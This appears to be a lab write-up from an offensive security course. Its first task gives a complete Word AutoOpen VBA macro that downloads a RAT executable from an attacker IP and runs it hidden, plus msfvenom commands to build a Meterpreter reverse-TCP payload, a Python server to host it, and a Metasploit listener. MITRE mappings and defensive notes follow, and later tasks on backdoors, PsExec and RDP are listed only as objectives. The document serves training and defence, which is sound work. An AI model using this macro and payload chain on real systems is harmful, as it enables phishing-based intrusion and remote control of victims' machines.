- [[Home]]
# Task 1: Macro Creation and Delivery
* **Objective:** Create a malicious macro in Microsoft Word that downloads and executes a payload, demonstrating the technique threat actors use in phishing campaigns.
## Macro writing
* Open Word and navigate to **View > Macros > View Macros**
* Enter "AutoOpen" as the Macro Name and click Create
* In the VBA editor, delete the default content and paste the provided macro code:
```
Sub AutoOpen()
    Dim objShell As Object
    Dim objHTTP As Object
    Dim objStream As Object
    Dim strPath As String
    Dim strURL As String
    
    ' --- CONFIGURATION ---
    ' REPLACE THIS WITH YOUR ACTUAL IP ADDRESS AND RAT NAME
    strURL = "http://YOUR_ACTUAL_IP:PORT/RAT.exe"
    strPath = Environ("USERPROFILE") & "\Documents\launcher.exe"
    ' ---------------------

    ' 1. Validate URL
    If InStr(strURL, "YOUR_ACTUAL_IP") > 0 Then
        MsgBox "ERROR: You must replace YOUR_ACTUAL_IP with your real IP address.", vbCritical
        Exit Sub
    End If
    
    On Error GoTo ErrHandler
    
    ' 2. Download File
    Set objHTTP = CreateObject("MSXML2.XMLHTTP")
    objHTTP.Open "GET", strURL, False
    objHTTP.Send
    
    If objHTTP.Status <> 200 Then
        MsgBox "Download Failed. HTTP Status: " & objHTTP.Status, vbCritical
        Exit Sub
    End If
    
    ' 3. Save File
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Type = 1 ' adTypeBinary
    objStream.Open
    objStream.Write objHTTP.ResponseBody
    objStream.Position = 0
    objStream.SaveToFile strPath, 2 ' adSaveCreateOverWrite
    objStream.Close
    
    ' 4. Verify File Exists
    If Dir(strPath) = "" Then
        MsgBox "CRITICAL: File was not saved to disk.", vbCritical
        Exit Sub
    End If
    
    ' 5. Run File
    Set objShell = CreateObject("WScript.Shell")
    ' Use cmd /c to ensure proper batch execution
    objShell.Run "cmd /c """ & strPath & """", 0, False
    
    Exit Sub

ErrHandler:
    MsgBox "ERROR " & Err.Number & ": " & Err.Description, vbCritical
End Sub
```
**NOTE:** Insert your kali IP and port on line 10  
## VIDEO DEMO: Macro code paste in VBA  
https://github.com/user-attachments/assets/02e4aca2-d721-43f0-8881-7875ba2ec90b

Generate RAT and host it:<br>
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=6666 -f exe > RAT.exe
cd ~/Desktop
python3 -m http.server 8000
```
After the connection is set up, go to your Word macro tab and click the green arrow button.
## VIDEO DEMO: Macro execution and download
https://github.com/user-attachments/assets/1aa96476-b4f8-4428-9cb2-6ad193a68e25

Set up Metasploit listener:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.39
set LPORT 6666
exploit -j
```
After your listener is set up, repeat the steps for hosting the RAT. 
## VIDEO DEMO: Meterpreter session establishment

https://github.com/user-attachments/assets/f30c4a21-d52c-4305-9f33-47557a74b832

## Tech Journal Submission
### How does the macro achieve code execution?
* First it downloads using `MSXML2.XMLHTTP` to make an HTTP GET request to an attacker-controlled server and fetch a malicious executable in memory. Next it saves to disk using `ADODB.Stream` to write the downloaded binary to `%USERPROFILE%\Documents\launcher.exe`. It then verifies the file actually landed on disk before proceeding which makes the attack more reliable. Then it executes `WScript.Shell` to spawn `cmd /c` which runs the dropped executable. The `0` parameter hides the window so no console appears, and `False` means it doesn't wait for completion. The document returns to normal while the payload runs silently in the background.


| Step | Technique | ID |
|------|-----------|----|
Macro execution | Phishing: Spearphishing Attachment | T1566.001
Payload download | Ingress Tool Transfer | T1105
Execution via Office macro | User Execution: Malicious File | T1204.002
WScript.Shell execution | Command and Scripting Interpreter | T1059
Writing to Documents folder | Hide Artifacts | T1564

### Why is the "AutoOpen" macro name significant? 
* `AutoOpen` is a reserved VBA macro name that Microsoft Word recognizes and executes automatically when a document is opened — no user interaction required beyond opening the file.
### What defensive measures can organizations implement to block macro-based attacks?
* Disable macros by default via Group Policy (Most effective) - Microsoft provides GPO settings to block all macros, allow only digitally signed macros, or disable macros without notification.
* Attack Surface Reduction (ASR) rules - Windows Defender ASR has specific rules that block Office applications from creating child processes, making executable content, and injecting into other processes
* Application whitelisting — Tools like Windows Defender Application Control (WDAC) or AppLocker can prevent `launcher.exe` from running from the Documents folder since that's not a standard executable location.

# Task 2: Backdoor an Executable 
* **Objective:** Add a backdoor to a legitimate Windows program that you’d use on a day-to-day basis , demonstrating how supply chain attacks and trojanized software can be used to maintain covert access.

# Task 3: Credential-Based Lateral Movement with PSExec
* **Objective:** Use stolen credentials with Metasploit's PSExec module to gain remote access to the target system and enumerate it using Meterpreter.

# Task 4: RDP as Initial Access 
* **Objective:** Enable Remote Desktop Protocol on the target system and establish a graphical remote session using compromised credentials, demonstrating how attackers use RDP for hands-on-keyboard access and lateral movement.
